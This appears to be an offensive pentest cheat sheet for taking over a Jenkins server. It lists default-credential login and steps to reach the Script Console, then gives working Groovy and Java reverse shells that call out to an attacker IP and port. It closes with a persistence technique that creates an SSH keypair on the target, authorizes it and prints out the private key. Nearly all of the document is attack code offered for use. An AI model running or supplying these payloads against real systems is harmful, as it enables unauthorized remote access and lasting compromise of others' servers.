# Jenkins 

Server Compromise

## Requirements: Access to a jenkins dashboard and script console

## Steps:

#### 1) Authenticate to the Jenkins instance. Try common credentials like: (jenkins:jenkins)

#### 2) Dashboard

#### 3) Manage Jenkins

#### 4) Script Console

#### 5) Setup listener

#### 6) Run a groovy reverse shell script

Linux

```
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/10.10.14.15/8443;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

Windows

```
def cmd = "cmd.exe /c dir".execute();
println("${cmd.text}");
```

Java

```
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

# Alternate Method: Create SSH Key-pair for SSH Access (Requires SSH port being open, and use this in case the reverse shell doesn't work)

## Command running template:

    def proc = "id".execute() (Replace the "id" value with any OS Command)

    def b = new StringBuffer()

    proc.consumeProcessErrorStream(b)

    println proc.text

    println b.toString()

## Command Steps:

#### 1) Show working directory

    pwd 

#### 2) Verify the home location of our user

    env 

#### 3) Build an .ssh directory

    mkdir .ssh 

#### 4) Create SSH keypair for our user. THE PASSPHRASE IS: ""

    ssh-keygen -t rsa -b 4096 -N \"\" -f .ssh/id_rsa 

#### 5) Copy the public SSH key to create the "authorized_keys" file

    cp .ssh/id_rsa.pub .ssh/authorized_keys 

#### 6) Print the private key to copy locally

    cat .ssh/id_rsa 

#### 7) Attacker: Give the correct permissions to use the key

    chmod 600 id_rsa 

#### 8) Attacker: SSH into the target user using the key

    ssh -i id_rsa USER@IP 
